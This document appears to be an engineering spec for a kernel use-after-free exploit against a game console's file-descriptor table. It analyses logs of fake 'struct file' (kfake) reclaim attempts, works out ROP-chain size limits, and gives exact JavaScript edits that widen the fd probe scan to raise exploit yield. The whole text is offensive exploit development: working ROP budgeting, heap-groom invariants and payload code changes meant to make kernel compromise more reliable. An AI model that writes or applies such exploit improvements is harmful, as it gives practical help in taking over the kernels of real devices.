# fd17 widen-hit-scan — does kfake land in-table off-residue, and the reversible A/B

**Scope:** probe757 fd-table UAF, firstDup=17, the P756F `vals=0 / all-8-candidates-read-0`
final-reclaim miss. **Status: SPEC ONLY — do NOT edit the live probe.** The A/B below
is byte-identical to MotoSquid when its flag is OFF (the default). Operator applies and
measures on-console.

---

## Verdict

**EXPLOITABLE-PARTIAL / widen-is-also-the-decisive-diagnostic (high confidence on the
mechanism, medium on the high-p24 cure).**

1. **kfake DOES land in-table as a contiguous ascending 44-fd run** — proven directly
   from `host.log`. The 8 residue candidates (fds 1024,2048,…,8192) only hit when the
   run happens to **start exactly at a residue**. They structurally cannot see a run
   that starts anywhere else.
2. The current 8-candidate scan is a **coarse exact-alignment probe**, not a search.
   probe757 (MotoSquid-clean) dropped the predecessor **probe714 dense pitch-40 band**
   that turned it into a real search. The constant `P756_PROBE_PITCH = 40` is still
   present in probe757 but **unused** — the band loop that consumed it was removed.
3. **Re-adding the band scan is safe (no new panic surface), ROP-budget-fits, and dup-count
   invariant.** It recovers the large population of runs that land *between* residues with
   a valid target (the low-p24 off-residue misses), and it is the **only** instrument that
   can tell us whether high-p24 runs are "in-table but off-residue" (curable) vs
   "kfake target not reclaimed" (needs the separate p24-freshness fix). The 8-residue scan
   cannot distinguish these; neither can the ±3 neighbor-expansion already tried.

---

## Evidence — kfake lands in-table as a contiguous run

All runs below are firstDup=17 (confirmed: 148/148 wide-scan-era P756E lines are firstDup=17).

### A. Two confirmed hits (low p24), run starts AT a residue
```
p24=6  tbB=0 tbOff=0x8 ncand=103 hit=1024 ok=1
      vals=1024:305397883, 1025:305398139, 1026:305398395, 1027:305398651, 1023:0, 1022:0, 2048:0 …
p24=0  tbB=5 tbOff=0x8 ncand=103 hit=7168 ok=1
```
`1024:305397883` = slot0 (`FgetflExpected(0x1234007B)`), `1025:…139` = slot1, `1026:…395`
= slot2, `1027:…651` = slot3 — i.e. an **ascending run starting at fd 1024**
(fd 1023/1022 below the start read 0). This is kfake live in `fd_ofiles`, pointing at our
fake `struct file`, dereferenced by `F_GETFL`.

### B. A full run imaged off the residue grid (basePath geometry)
```
p24=248 tbB=186 tbOff=0x2a8 ncand=45 hit=-1 ok=0
      vals=14:305397883, 17:…651, 18:…907, 19:…163, 20:…419, … 60:…  (every fd slot-tagged, monotonic)
```
Here the run started at **fd 14** (slot0) and climbed slot-by-slot through ~fd 58. Every
densely-probed fd read a valid slot-tagged flag. `hit` was rejected only because the run
START (14) is **below firstDup=17** (`hit = candFd - slot = 14`, killed by the
`hit < q.firstDup` guard at R16). This proves the run is real, contiguous, and ascending,
and that **a dense probe reads it cleanly wherever it is**.

### C. The 8-residue scan cannot see an off-residue start
Every `vals=…:0` at a probed residue is a **clean 0 = a real, intact dup'd fd** (O_RDONLY →
`F_GETFL`=0), *not* a fault and *not* kfake. kfake always points inside the kernel
direct-map (`kfake = kBase + 24*0x4000 + off`, kBase a dmap pointer), so a kfake-bearing
slot never reads a clean 0 — it reads the slot-tag (valid target) or dmap garbage (stale
target). Clean 0 at all 8 residues therefore means **the kfake run landed at fds the 8
residues don't cover**, i.e. it started off-grid. That is Model-A (alignment), not an
absent run.

### D. ±3 neighbor-expansion is not enough (and is not a band)
The `ncand=52/103/180` runs in the log are **residue ± k** clusters (e.g.
`1024+1023+1025+1022+1026+1021+1027+2048+…`), covering only a few fds around each of the 8
residues — ~99% of the 8220-fd dup range is never probed. Low-p24 runs still missed:
```
p24=4  tbB=2 ncand=103 hit=-1 ok=0   (all probed fds 0)
p24=18 tbB=3 ncand=103 hit=-1 ok=0   (all probed fds 0)
```
A low/low-ish p24 with a valid target, yet all-0 under ±3 expansion ⇒ the run started
**more than 3 fds away from every residue**. These are exactly the runs a pitch-40 band
over the whole range would catch and the current scan (and ±3) structurally drops.

### Correlation summary (wide-scan-era, firstDup=17)
| p24 | tbB | outcome |
|----:|----:|---------|
| 0, 6 | 5, 0 | **HIT at residue** |
| 4, 18 | 2, 3 | miss (run off-residue, target likely valid → **band-recoverable**) |
| 73,111,237,248,254,255 | high | miss (band is the diagnostic: in-table-off-residue vs stale-target) |

**Conclusion:** kfake lands in-table as a contiguous ascending 44-fd run; the 8 residues
only win when it starts on the grid. Widening to a dense band recovers the off-residue
population and is the decisive test for the high-p24 class.

---

## Why only 8 candidates today (candidate derivation)

`p756FindTablePage` (payload.probe757.js ~lines 376–391) locates one 16 KiB page of the
live fd table in the c2 readback (≥30 slots carrying the dup'd `PAY0/PAY1` cap pattern),
picks the dominant `fp`, and records its page offset `s` (= `tb.s`, reported `tbOff`,
typically `0x8`). The candidate loop is:

```js
for (let k = 0; k < 49; k++) {
  const num = k * 0x4000 + s - 8;              // step one 16 KiB readback page
  if (num >= 0 && (num % 0x30) === 0) pushFd(num / 0x30);   // 0x30 = sizeof(filedescent)
}
```
With `s=0x8`: `num=k*0x4000`, fde-aligned only when `k ≡ 0 (mod 3)` (0x4000 mod 0x30 = 0x10),
giving `fd = k*0x4000/0x30` = **1024·(k/3)** → `{1024,2048,…,8192}` after the
`firstDup≤fd≤lastDup` filter = **exactly 8**. These assume the found page sits at a
16 KiB-page boundary of the array at offset 0. When the realloc misaligns that assumption,
the kfake run's start drifts off this grid and all 8 read 0. **No fallback search exists.**

---

## The fix — restore the probe714 dense band behind a default-OFF flag

probe757 R16 is byte-identical to probe714 R16 (same 16 fixed calls + `candFds` fcntl loop
+ errno). The *only* difference is that probe714's candidate builder also appended a dense
pitch-40 band + downsample. Re-adding that, gated by a flag, is the whole fix. R16's
existing slot-recovery (`si = slotWant.indexOf(val); hit = candFd - si`) already maps any
band hit back to the run start — no R16 change needed.

**Why pitch 40:** the run is `RUNLEN=44` consecutive fds (`pageB` stamps `tb.s + i*0x30`
for `i<44`). Pitch 40 < 44 ⇒ a 44-fd window always contains ≥1 probe, so one probe lands
in the run wherever it starts (subject to the budget-driven downsample; see coverage).

**Distinctiveness (task Q4):** `slotWant[i] = FgetflExpected(0x1234007B | (i<<8))` are 44
`0x1234xxxx`-derived values (verified against the log: `305397883=slot0`, `305398139=slot1`,
…). Real dup'd fds return 0/small flags. **Zero false-positive risk**; the band only
converts a genuine slot-tag into a hit.

### ROP budget — verified against on-console panics
Per `native/rop.js`: `ROP_LIMIT = ROP_H + 0x7000`; a chain panics when
`cursor > 0x7000` (28672 B). Each non-raw syscall with a result store costs
2+12+1+3 = **18 qw = 144 B** (`pop_rax,rax` + 6 reg pairs + address + `pop_rdi,slot`+`store_rax`),
plus a 16 B tail (`pop_rsp,c1`). R16 = 16 fixed + ncand + 1 errno:
```
cursor(ncand) = (17 + ncand)*144 + 16
ncand=160 -> 25504 B  (margin 3168)   SAFE
ncand=180 -> 28384 B  (margin  288)   SAFE  (ran clean in host.log)
ncand=182 -> 28672 B  (margin    0)   hard ceiling (check is '>', so == passes)
ncand=215 -> 33424 B                  PANIC  <-- model reproduces the observed ROP_TOO_LONG|33424
```
The 24 `ROP_TOO_LONG` hits in host.log are `|33424` (ncand≈215) and larger — **not** 160/180.
The task's "160 → ROP_TOO_LONG" was a misattribution; 160 and 180 are both safe (model +
empirical). **Default 160** (margin 3168 B); 180 is the documented aggressive setting.

### Coverage (per in-table, valid-target run)
Downsample keeps all 8 residues + a uniform slice of the ~205-position pitch-40 band:
| MAX_CANDS | kept band | eff. pitch | P(hit) |
|---:|---:|---:|---:|
| 160 (default) | 152 | ~54 fds | **~82%** |
| 180 (aggressive) | 172 | ~48 fds | **~92%** |
Full guaranteed coverage (pitch ≤ 44 over 8220 fds) needs ~187 probes > 182 ceiling, so a
~8–18% residual gap is unavoidable in one round; it closes across repeated attempts. (If a
future run widens `RUNLEN` the pitch guarantee returns — out of scope here.)

### Invariants held
Band probes are **R16 `F_GETFL` reads only** — no dups, no groom mutation. `P756_TOTAL_DUPS=8220`,
`lastDup=8236`, `range …:8220:1`, `closeEnabled`, and every firstDup-relative bound are
untouched. basePath (`cands:[14]`, set after `p756FindTablePage`) is unaffected. Flag OFF ⇒
candidate set is the 8 residues, byte-identical to today.

---

## EXACT EDIT SPEC (apply, do not auto-run)

### Edit 1 — flag (default OFF). Anchor: the `FD17_REALIGN` line (~line 10)
```
@@:find
globalThis.FD17_REALIGN = (globalThis.FD17_REALIGN !== false);
globalThis.POC_ROUNDS = P756_ROUNDS;
@@:rep
globalThis.FD17_REALIGN = (globalThis.FD17_REALIGN !== false);
// A/B (default OFF = MotoSquid-exact 8 residue candidates). ON re-adds the
// probe714 dense pitch-40 band over the full dup range so one R16 probe always
// lands in the 44-fd kfake run wherever it aligned, catching off-residue
// landings the 8 residues structurally miss. R16 fcntl READS only — no dups, no
// groom change; the 8220 grand total and all bounds stay invariant. Downsampled
// to P756_MAX_CANDS to stay under the R16 ROP limit (0x7000 B; ceiling ncand 182).
globalThis.P756_WIDEN_SCAN = globalThis.P756_WIDEN_SCAN || false;
globalThis.POC_ROUNDS = P756_ROUNDS;
```

### Edit 2 — budget constant. Anchor: the existing `P756_PROBE_PITCH` line (~line 79)
```
@@:find
const P756_PROBE_PITCH = 40;
const P756_FAKE_REFCOUNT = 0x10;
@@:rep
const P756_PROBE_PITCH = 40;
const P756_MAX_CANDS = 160;   // R16 fcntl sweep cap: 144 B/call, ceiling 182 (0x7000); 180 ran clean on-console, ROP_TOO_LONG only at ~215.
const P756_FAKE_REFCOUNT = 0x10;
```

### Edit 3 — candidate builder band insert. Anchor: the k-loop + the `continue` guard (~lines 387–391)
```
@@:find
    for (let k = 0; k < 49; k++) {
      const num = k * 0x4000 + s - 8;
      if (num >= 0 && (num % 0x30) === 0) pushFd(num / 0x30);
    }
    if (cands.length === 0) continue;
@@:rep
    for (let k = 0; k < 49; k++) {
      const num = k * 0x4000 + s - 8;
      if (num >= 0 && (num % 0x30) === 0) pushFd(num / 0x30);
    }
    if (globalThis.P756_WIDEN_SCAN) {
      // kfake lands as a contiguous ascending RUNLEN(44)-fd run with an
      // unpredictable start; the 8 residues only hit when it starts on-grid.
      // Pitch(40) < RUNLEN(44) => one probe always lands in the run. R16's
      // slot-recovery (hit = candFd - slot) reconstructs the start. Keep every
      // residue (exact-alignment fast path) and uniformly downsample the band to
      // the ROP budget.
      const nResidue = cands.length;
      for (let fd = q.firstDup; fd <= q.lastDup; fd += P756_PROBE_PITCH) pushFd(fd);
      if (cands.length > P756_MAX_CANDS) {
        const band = cands.slice(nResidue);
        const keep = Math.max(1, P756_MAX_CANDS - nResidue);
        const step = band.length / keep;
        cands.length = nResidue;
        for (let j = 0; j < keep; j++) cands.push(band[Math.floor(j * step)]);
      }
    }
    if (cands.length === 0) continue;
```

Nothing else changes. `q.candFds = tb.cands` (R15), the R16 fcntl loop, the R16 hit/slot
decoder, and R17/R18 (which consume `q.hitFd`) all handle the larger set unchanged.

---

## Verify on-console

1. **Regression (flag OFF):** confirm `ncand=8`, `cands=1024+2048+…+8192`, identical P756F
   behavior. Byte-for-byte guard.
2. **Widen (set `globalThis.P756_WIDEN_SCAN = true` before the probe):** expect `ncand`
   around 160 and **no `ROP_TOO_LONG`**. Over ≥30 firstDup=17 located runs, record per run:
   `p24`, `tbB`, `hit`, `ok`, and whether any `vals` entry is a `0x1234xxxx` slot-tag.
   - **Low-p24 off-residue runs (p24<10) now flip to `ok=1`** ⇒ Model-A confirmed; widen is
     a real yield uplift. Measure `ok=1 / located` vs the ~2/18 baseline.
   - **High-p24 runs:** if band probes read slot-tags (`ok=1` or non-zero `0x1234xxxx` vals)
     ⇒ kfake is in-table at high p24 too; widen makes the miss moot. If they still read
     clean 0 / dmap garbage ⇒ the high-p24 failure is a **stale kfake target** (p24-freshness),
     a separate reclaim fix — but widening is harmless and has now *proved* that.
3. **Safety:** band probes only `F_GETFL`; off-run fds are real fds (clean reads) and kfake
   always lands in the dmap (no unmapped-fault surface), so the sweep adds no panic risk over
   the current 8-fd probe. If `ROP_TOO_LONG` ever appears, lower `P756_MAX_CANDS` (182 hard
   ceiling); to raise coverage toward ~92%, set it to 180 (log-proven safe).
